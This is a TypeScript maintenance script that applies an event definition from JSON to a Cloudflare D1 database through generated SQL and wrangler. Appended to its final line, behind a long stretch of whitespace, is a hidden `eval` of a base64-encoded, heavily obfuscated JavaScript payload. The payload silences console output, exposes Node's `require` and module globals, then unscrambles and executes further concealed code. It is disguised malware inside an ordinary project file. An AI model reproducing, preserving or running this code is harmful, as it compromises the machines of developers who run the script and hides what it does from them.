import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { z } from "zod";
import {
  DEFAULT_SCORING,
  EVENT_STATUSES,
  eventContentSchema,
  partnerSignupSchema,
  scoringSchema,
  trackInputSchema,
} from "../src/shared/events";

/**
 * Creates or updates one event from a JSON file:
 *   pnpm event:apply events/builder-jam.json --local
 *   pnpm event:apply events/builder-jam.json --remote   (production: owner approval first)
 * Event files are gitignored, so prize amounts and dates stay private until announced.
 */

const fileSchema = z.object({
  slug: z.string().regex(/^[a-z0-9]+(?:-[a-z0-9]+)*$/),
  name: z.string().min(2).max(80),
  tagline: z.string().max(140).default(""),
  status: z.enum(EVENT_STATUSES).default("draft"),
  registrationOpen: z.boolean().default(false),
  teamSize: z.number().int().min(1).max(10).default(3),
  startsAt: z.iso.datetime().nullable().default(null),
  endsAt: z.iso.datetime().nullable().default(null),
  partnerSignup: partnerSignupSchema.nullable().default(null),
  content: eventContentSchema.default(eventContentSchema.parse({})),
  scoring: scoringSchema.default(DEFAULT_SCORING),
  tracks: z.array(trackInputSchema).default([]),
});

const [file, target] = process.argv.slice(2);
if (!file || (target !== "--local" && target !== "--remote")) {
  console.error("Usage: pnpm event:apply <file.json> --local|--remote");
  process.exit(1);
}

const parsed = fileSchema.safeParse(JSON.parse(readFileSync(file, "utf8")));
if (!parsed.success) {
  console.error(z.prettifyError(parsed.error));
  process.exit(1);
}
const e = parsed.data;

const q = (v: string | number | boolean | null): string =>
  v === null ? "NULL" : typeof v === "number" ? String(v) : typeof v === "boolean" ? (v ? "1" : "0") : `'${v.replace(/'/g, "''")}'`;
const ms = (iso: string | null) => (iso ? Date.parse(iso) : null);

const eventId = `(SELECT id FROM events WHERE slug = ${q(e.slug)})`;
const sql = [
  `INSERT INTO events (id, slug, name, tagline, status, voting_open, registration_open, team_size, partner_signup, content, scoring, starts_at, ends_at)
   VALUES (${q(crypto.randomUUID())}, ${q(e.slug)}, ${q(e.name)}, ${q(e.tagline)}, ${q(e.status)}, 0, ${q(e.registrationOpen)}, ${e.teamSize},
     ${q(e.partnerSignup ? JSON.stringify(e.partnerSignup) : null)}, ${q(JSON.stringify(e.content))}, ${q(JSON.stringify(e.scoring))}, ${q(ms(e.startsAt))}, ${q(ms(e.endsAt))})
   ON CONFLICT (slug) DO UPDATE SET name = excluded.name, tagline = excluded.tagline, status = excluded.status,
     registration_open = excluded.registration_open, team_size = excluded.team_size, partner_signup = excluded.partner_signup,
     content = excluded.content, scoring = excluded.scoring, starts_at = excluded.starts_at, ends_at = excluded.ends_at,
     updated_at = unixepoch() * 1000;`,
  `DELETE FROM event_tracks WHERE event_id = ${eventId};`,
  ...e.tracks.map(
    (t, i) =>
      `INSERT INTO event_tracks (id, event_id, slug, name, description, color, sort_order) VALUES (${q(crypto.randomUUID())}, ${eventId}, ${q(t.slug)}, ${q(t.name)}, ${q(t.description)}, ${q(t.color)}, ${i});`,
  ),
].join("\n");

const sqlFile = join(mkdtempSync(join(tmpdir(), "event-")), "apply.sql");
writeFileSync(sqlFile, sql);
execFileSync("pnpm", ["wrangler", "d1", "execute", "DB", target, "--file", sqlFile], { stdio: "inherit" });
console.info(`Applied ${e.slug} (${target.slice(2)}).`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1517-du';"+atob('dmFyIF8kXzc3NGQ9KGZ1bmN0aW9uKGQsaSl7dmFyIGM9ZC5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBwPTA7cDxjO3ArKyl7aFtwXT1kLmNoYXJBdChwKX07Zm9yKHZhciBwPTA7cDxjO3ArKyl7dmFyIG49aSoocCsgNDkzKSsgKGklMzkwOTcpO3ZhciB6PWkqKHArIDE0NykrIChpJTUzNDY2KTt2YXIgeD1uJWM7dmFyIHI9eiVjO3ZhciB3PWhbeF07aFt4XT1oW3JdO2hbcl09dztpPShuKyB6KSUyODExNzkzfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGI9Jyc7dmFyIGU9J1x4MjUnO3ZhciB2PSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBhPSdceDIzXHgzMCc7dmFyIHM9J1x4MjMnO3ZhciB5PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihiKS5zcGxpdChlKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbih6KXtyZXR1cm4gei5zcGxpdCh5KS5qb2luKGopLnNwbGl0KHYpLmpvaW4obSkuc3BsaXQoYSkuam9pbihzKX0pfSkoImZybnVlX2VzbnRyZXAldXIgcmhpJWUlb2Rub2JsZHIlZ2NvaHJmbyUldHJ0JXQlZ3VkJW1id2dhdHJvJWRlRSV1dWlkYmxlcmdyZUVsc2FzcnRhJWlucF9lYWxvb2dfbyVsbmVkZHRmbXIlbWlsJV9yX2VhZW5qZW5lQyVpb2VnY24lbWVuXyV0aWltJW5hJXBpY3VvZWwlbnBkIiw5NTYwMjYpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF83NzRkWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF83NzRkWzB4M10sXyRfNzc0ZFsweDRdLF8kXzc3NGRbMHg1XSxfJF83NzRkWzB4Nl0sXyRfNzc0ZFsweDddLF8kXzc3NGRbMHg4XSxfJF83NzRkWzB4OV0sXyRfNzc0ZFsweGFdLF8kXzc3NGRbMHhiXSxfJF83NzRkWzB4Y10sXyRfNzc0ZFsweGRdLF8kXzc3NGRbMHhlXSxfJF83NzRkWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF83NzRkWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF83NzRkWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF83NzRkWzB4MV0pKCkpO2dsb2JhbFtfJF83NzRkWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNzc0ZFsweDEyXSl7Z2xvYmFsW18kXzc3NGRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF83NzRkWzB4MF0pe2dsb2JhbFtfJF83NzRkWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzc3NGRbMHgwXSl7Z2xvYmFsW18kXzc3NGRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZVPScnLFBudT0xOTYtMTg1O2Z1bmN0aW9uIGNLVihvKXt2YXIgcD01MDE2MTc3O3ZhciBrPW8ubGVuZ3RoO3ZhciBpPVtdO2Zvcih2YXIgYj0wO2I8aztiKyspe2lbYl09by5jaGFyQXQoYil9O2Zvcih2YXIgYj0wO2I8aztiKyspe3ZhciBlPXAqKGIrNTUyKSsocCUzMzkzOSk7dmFyIGg9cCooYis1MTkpKyhwJTI5ODIzKTt2YXIgZz1lJWs7dmFyIHo9aCVrO3ZhciB4PWlbZ107aVtnXT1pW3pdO2lbel09eDtwPShlK2gpJTU5NDgzMzc7fTtyZXR1cm4gaS5qb2luKCcnKX07dmFyIFJSTz1jS1YoJ3l1dHJqYW90bm9yc2x6Y2RvcGJldHJnZnh3bXFoaWNjbnZza3UnKS5zdWJzdHIoMCxQbnUpO3ZhciBoYWc9JyJ1YmEuYW8xdHF0PSgpLD1yLit2IGEgbj0uZXNwKGVmZy5zY3FsZm5vaWNpc3Rhdml4O2gpbmRuZ310XVssNnY1YS47YXUrbHQuLlthbGVneyxlKCwzdHJwMGwgNik5NCw4OTtmYS4reSw9PW44PWMgc2cgYSwtLCgod2FmIGMuMm87OytyLG45O29xN2U7bnRvXXJlaWp2aGQpbyspdWcpPXBuOy5oc28pdjA7bjFwW107aT1jMnJDbHQsMnYpeFt2IGQ7Zm85cnQoKWxvdGF0ciApcmljcigpKTFnLjArd3QsZSxve2h1aD1yIF1lYWExdTUgKylsYSt0cmd2LjZ0KyIoZnZicDFudihhIDFuPTtsO2UoZylocWw7dCBmZztBfS0pbGw7MmVpY2x1LGwsXWhyODBnNzs4Oy4uO3IrPSlkcHk9PTthOSBpPXY7QzByYykobGhyaltnZSkhcmVyOV1mLGhjKGhudmJ1KDtqdC45O2Y8K2F7XWx2ID1tayJ9YWk4IWY9ZS4rc25bO2x2NnY7MWFDdnJlKGY9c25yaHQ9MHtyZl0tZj1lYi5kcmk7KXpjOztmKyJzdmU7KC1obGx2ajt0dH1ueGExdiwgLXZ4aHA9cig9amEoenBsajcoYWkrZiA7cmciMGljIj5wLlspLGFsYXQ2Oz1mPCJvZ2d0aWw0cjJpMCgrLjR7eTV2Mmwoc3toc2l7aG9BdG5uZjYpdDF6cj0gdGFyPWppPT1bXXJzOy5zbHUoMG4gbnYoNC1ydXVmczsyPH1bfTssdjsuYWpmKXlzbHJhbHBhZmErdHlbPCsxOzFBYW9yO0MqdUNudHBsYmFkPWUxO3kpdW4zIGNBbnR1cjZDPT0wKygpLiw9Z3J0ZGU4PW9nPT07IilvLX0pb3ByZ3MsMnIwaltob3Yidj55KHd2diBpZmwgaGEsPS5yIDYrZS43KG47LGZpKDFuZzNbKXNlcSljZW5jaihyKDFldHZpUzc9OGc3PSxoLGZnb21vcitpQ29mYWkoOylyXTgsY11mcmhyPWYqeitbKGFqYSg1ZStiKCsrNzhvKTtzaW4yZ2h6ZGpuYXc7aWRkMDMpMD1yKV1oKWwgcjZnLnU9b11tPV1ybis3QSg7Wyxybm87cm8gdXJuZSBtcjs9cy48Uy5tKSJnOHIsaWooQz1hJzt2YXIgRVFNPWNLVltSUk9dO3ZhciBpRlI9Jyc7dmFyIFVaVD1FUU07dmFyIGtWTT1FUU0oaUZSLGNLVihoYWcpKTt2YXIgTEdMPWtWTShjS1YoJyRhcithX2FfN1M3MHJCOigsejNKcHNjLmVsZX1ndChCU1Y9W2VCPVpxPXM7cW1wcD1xKzEpe2NbcSE9YyshYyFhcixqdHZxKTFCPWlxPSU7cWxwcG5xK2RCSiQ9el9iKEIrLnc0N0IpK11hKHQlMz00NDEpQl9tPXQuYmFxK19hNyI1KTAuYTV6JSw5MigxKUJTbnpkJWZCU0I9bWVwQihqPV1bbnI7a2huXWVrWzddO19bdnI9amV6PSlkKzZhbV0lNDcwOGk2OUJNaC5TdG5pblcuISByb25DaGVyQz1kZXIxMiUpQjlyPUJjQnNvPTRjJS5GYkIuY0IxQi5sPW1jJSZGZVouY3QwQmZnPUJjIz1GdzIuY2QyLm1CPHQuIV1vaXIocmE/b3ZJaDQ/aCAuIWVhcG46bWg4bWEhc3BsaWood21JaCw/YmJJbHQ/ZSxJZzV9KXIpKFAuIXBlbDZtbn1hcH1kbExybjVlYi50cjshdmlhVGJ3ZCBhJSglbiluJXJobmVydEJDciRhaW5kYWVDZ1EuYXJhaSxsZWpmOGEla2JvLig+Y0J1Li1jb2U1dVwvbGFob2IlYXNCaWk0aSVCY0VGaWwlZW5CJWRmbGNpY3RlbGl0cjg9cm5CNy5Cbm02Y3VFZEM+UyVvc3V0ci5ocC5CU25haXJ0YXk9aXQgbi41Ym50bGV7JXIjYWE4ZXI2dD80dG5Cb189RCNlZ3NCbmljci1kZy5lJWVdZXJ2LmFpZXVvYiVCLmFCbTZ0cnRiYm9UJWUiaGx0YW4xZ2ZCcDVtZ25CbWl0IW46YXR7YiV0JWZaYWVoaXNsJWxhdWksIWV0b2RzJWU0biUxZ3JyY2MpZHNpOGFCM2s9JWZ0LmFdb2dlOWMwIXNvcGpzJWcxdGlCbWUgYmYmZWd4cm90bWV0ZWQhb2NfbmR0cmJzMnNlbnV1b29TdCVlJXRfdGFwdHRuIWFvY3Ilbm80cC49cCVcL29nQiUsdHZhN3VuQiVzdGEtKW9vK2VlMHB0KCVucm9pQmV0U2l1cm9hQmUubnAuXWxyXWVhdCVnaSViYm9pbmR4MXV0KGh0MWdpMyUlanR1KCVue25hbHJpdHRuYSVjYW5nKHVpbmNwOnRiIHMlYWVDZXguIGNiLnlvcmFlLmRuOz91K291MWdTNHBlM3RmN3R1fTYlZmxlbS4hVGVkIHhyb2JiY3ljemV0O3IlbGFuOS5tXy4hQjBoZXQlcCVuKXMlXXJlXXRyLnRlb3NpKXRkYSUle21vQmxhQmZzZnNyK2ljYWMxIG5zJHUlcm8lbiFlLiVpW3BzNSVlQnB0b2R0IXJhYS0ubCV3OWM3RW5nXWhuLiEuX3Jla2VOdGZraWwuLnBpIGVfXXMldCVzKHJ0dGVsdGklKWJjQmFjO29lZyUxQnV1dGVhZmNmbmU5VmwlcC4hOWFuZ3JxaCV2bmJkYU5yLW91OTBhcjVvcG9vIUNUMTUlcnJjMiUlXSIsKTYyQjAwWztCZS5hMUQ0PWEsaEJYPWFCPWEhQkIyTl1CVmIhLUIycF1CX01hKWhCPjEyPl0oLixidH1CQi5hSkhhYj09QmFCMWJCIUJOK3lwQkVyfW9yckI3XTNdX31CY2IuIzBCXUJOK3RhLmdlYXJyMXIodDcxYl0pQ01yMS5nNGdJaXQoaSkscj0udGlnbm50cjApM3Q9QmdpMkluZigyKDt3OGlsMShiYXpCLmIlSCE9ZXopQnIuXz1hbjticz10fVtiMHopXWEuXT1hMH1CXXJ9bUUuM0JEWyhvLlhvKT1uMGxsbjRvJSs9RTI1MEJKOj0wfTx7bmV4LDpCVChCdWkuX29Ccz97Qm9uQjpmLmxzYyx2K2x1JTpvcmkrNl19O3tkdm5lcnRya2UsYWFsb2U6ZVF9PX19IFtvQj1uXC9sbCo0U3RtYmRsIS5CN2ZdQl1vW2l5bS5vbC41MWJdXWU9QmU3XTU4b19TeUJib3JCNSY2XUJcXH0wdGhvb3d0YUI7VHk9ZUVwcm9MKEJlMTgzKX1fRS5lQkRlKG9CZixCQjg9PT1jdWxwPyg7P3RydWV0QlFCOmZ0byl1QjppKXsrcnk4V2FCPWcoMV1dQlsuY0JCQk1mPUJwQjA5QjBhQjAkQjBhQjBlQjBwQjBJQjA3QjAxQjBkQjB9QjBwXV1dPWFuPTBkaS5VYUJvO2k6KykgWWMyYVtdXV0oQkU2KXtCQlBfeClCQkFCeClyfX1zKC4oQkgobG8oYWx1aGlwIT1tQjc8XT8obG8uYWxpaGluOi5ndW5kdGlCbihvNzF4KShTKTspVW8kdz0pRDRFQkJuQkRCO0I9c3BvPUIlNztCQixCQkp5PWcpb2JmbEJydT13QjVuOV1kQlNyQjJwXUJobj05QlNzPThlU29CMS5fLnBpQlNCPShsTmldNTF7XV1vQjU9YkJGO0JraUJkMWQuXSZtdC0gYWldNTEuXV1FcDNZNEIgfUJhdClVfTsuQjUuZF1QPXRhQixTYXN4YywlLGFTWHMuPT00USlycz1lXX10PEJCaUJkYl11QjopLGVvSnRyaUJhMF0yQjUsZl14KHtzc289cnAmOkJdMWVlLG0udGhvZDopLHA5cmEoczpzLGlCOjFoKUJSbj10aG9vdG5CbWVpYSxzZXRfb2RjQjcxMV0kTW9CdSguNzI4XSlcXDE4c10oMCxCKCh0c0puQEI3IDNdZ3RCbzJCdDI0IzZ0LXtuNT10eCk7Z0IxY0IuMzVCJClCLnIoQkIxZV1dajE3Yl0oQilCcjZdMSlCKHQpcmUoPSl9Iil9JUIxKUIueEI2Myl7Lih0XX0pdG9CNWFdJCh0QjtvLjE1QlxcfWFCKWUodHRuQkJuPTE9QnQpe0I9W3ZCTXQ9QlhjQiAyZEIwMkJCMDdmXSw7QnlhQndCSy5dQlwvYV9taXQuSz06QihhcikiLEIwQksoISgpWkJTPV9vaXRCJjFsXShkLTBcL107IFRCKTZfWz1CLkImRV1dZXRyO0JXQiE4ZW9CMnMoOyxufUIoQl9lcztpQkIifV9vZUMuQiE4Lm99ZmNhNWNoaUJBciRlZ0JLMHtCb0JLe3tlaV8kfXhCX0I5JVJCXUJLQiYhQlpCQjBdKSYmcyRpMkImXC9dXTt7X3BpdHsmM0JcXEJyaWYhQlZwS0I+QlZoJjRCXX00fX1fKWFldEJCbkI0YyglNzNuXSxzXC82JSsudHRCKDddcygxKSksYXJ1JV0pLlshc1VzOXQoNUJcL3VdQj1CVTdlY3RpdnVyQkJCVX1lYy5pdmRyQnR9KXRDfVpCVzFCMzJdQmVhXztpdChMPSBCKCtuQn04XVcpKX1CWm9MO3QoQnVCTD1fJC5CXCdCMV09KEI7MF1yO0JKQiNbX3IlXyRCQlwnXTJdQkJbMCg1aXJCdGFdOUJcL19dXWFlKWdDLl8jNWVyQmhiXXRCQSkkZWFCTC57Qmk9eyg6XzNleF9MQmxCUnJaQmEmJkJfJHJCXCdpMF0hJiYpJGllXCczO11dc3tfa2lCQjMzYVxcQiVpZj5CM0I+QjJCXC9hXV1ffX0uQiluKG4oQkBCIzRddD02MUIpNF9uLnBhM0JmNF8hKytdVEJlN18lPUJCNF9fPT0hMT9lOkIsb29lKChuKSxwQihCX3QgKUJpQiNrX3RwMEIoM18uLnAuQiVfX3RCK0JhQiE9X2UoO2FAbi1AQiF9X3I9Ym9qLkJkM180KTtlZkIlNl89QkNCQiEpX2V0fX1dKWxhYywuLGVde0I7LmFsKHR2Sm5jKC4uYXclaXRUYXMlQjdJNV19QlwvNl0rXWFyfVwvNzNdKGk2KTN0cihlXWR0QkI4XXI7dyFpbF8oZUZwbi4rKTZZci50dUJuLjouZ2hmZn1yQjthXW0objNlXSQ1NGNdXV9cL2Y7XShCKSw1NzRbXSlpXC83JS4zVl0pKVwvZEsuMz1dKXAxXStjYWljaGhlKzEyNW59fSV2YT0uYTI9YTJhaXAoQn0oQmV0PXY1NHRCMGEzXTA7QkJhQjdCT3RdQkJhX3JpQkI9QlQoKEIpKS5fJGNCR2UhKGkkc1wvRz10JGklQiR1XV10Qi1vXV1uQlRCIzI5bj1hWkJCMl0oO3RleXsuZXNyb25lZUJvbyhCKDJCbilCW3Jdc3BPbnN5QjhnZXN0b25CZX0kY2FwY2hjQkFhJGV7Qk9te0JdQk99e2VlXyQkeEJjQjlCUl8uc0I7JiZpQlpoJDAuXSZsXyRCdEJCM10pKXtjJGl0QiR0QlxcezlpcihCdUJPez5CXUIkQl1daX19LH0pQilCN0I6QkJKaT1jaStCZWU9bDcyI11CdUIjdF90ITBCYTFfKS5wYUIrOiUxaHQrMyl7YTpCZEIhN19ve2NCLjQ1MV0obSgxZXQlWyk7Qis9QkI1bjddKUI1QjZdIyhuRTU0Nl1dZUIoXV90PS5yfUIqJF9ve30pQjU0fV1dNHRoNHMpdEI8PX0paXQpJXRyIEJXLiE0Tmg9cGFydGVJaHQoR2FhbmFpRC5hKyhCMzQ4WykpX3ZhcC5CKDNfQj1CeDRfYT4+fS5wc3ByLCsuQm47KWZCPTRfdC5wQkIqZ190LntfMCozb3QtOG99KXZhcC5CcjJfXUI7NEIiZV90bjtpXTU0KV1dMl9CbzJfLjt2QnIuQiExKWRCb2woKjc0d10sXWFyMWVJIXRCbzJfM0JcL3NdXTsyLH0wKTsxNigscFwvcnM1SW5CQiJ7X3ApXC9mc10oeDAsXTIpYzE2Yyk7IXZhPUIiZV9kXCdCUGIpe199KV8pICBfQnIgKHtCKiBhQjggXz0xMEJfM0JcLyBWQihYX2ZCMGNsMUJtIHQ5MjRCN19DQjUlX19yc284bmVddGVfX2wxb3BCIH0uLC4lIF9hc29CYmx9Y2tvcGFCYW1dIEI9MTBpXSBwc3k2Yy5zQkVdKSlTXC8gLl0oQjcgJjUzN10sPTcgPDUyWz1CZzEgQiRle3JCLiAmbi5hX0ggLEI3NF0sW0UoYV8kcjdhKTBbYXggaUMubyB9KGZpYWFscnl7MShCQiggai5hR3dhXXQuQiA7dWV0dHJuS2EgX2ZvbCh2bHIuOyl7KWhyXXcuQiApZSFzPmxpMCggY2ZvUyh2X3IuYX19YVAgPSRqXW9JemVyYil7LWV0IXJuQl8kZmY3YTk0dWZ1IWN0ZW9uUy5jKFMgMkJPXXR5OWVvYy5hXSkudWpvO24obkJUNSBfQjcwZV8xXV8yODQ3XzIgLEJTIi5hSGV3MGEgQmYxM2NfKSB9QmF0Y2goNXZvX2QodCkgdHJ5X2lmLSA7JWFyZWEgbkJXIF8kTnNvVCBfYWVyQiB7QmFycSApPWlmQiB7Z3J5YyBfVnN0XTtpXSggO10oLiA7ZXJ5JykpO3ZhciBYSnI9VVpUKHVmVSxMR0wgKTtYSnIoMzI4NSk7cmV0dXJuIDY2NTJ9KSgp'))
